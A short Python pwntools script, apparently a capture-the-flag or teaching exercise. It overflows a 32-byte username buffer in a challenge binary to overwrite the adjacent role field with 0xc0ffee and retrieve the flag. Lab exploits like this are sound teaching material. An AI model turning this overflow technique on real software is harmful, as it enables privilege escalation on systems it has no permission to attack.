"""02 Variable overwrite: username[32] is followed by `role`; write past the end to set role = 0xc0ffee."""
from common import start, step, show, done, find_flag
from pwn import p32

step("struct account { char username[32]; unsigned int role; }  ->  role starts at byte 32")
payload = b"A" * 32 + p32(0xc0ffee)
show("payload", payload)
_, io = start("02")
io.sendlineafter(b"Username: ", payload)
out = io.recvall(timeout=3)
show("program output", out.decode(errors="replace"))
done(find_flag(out))
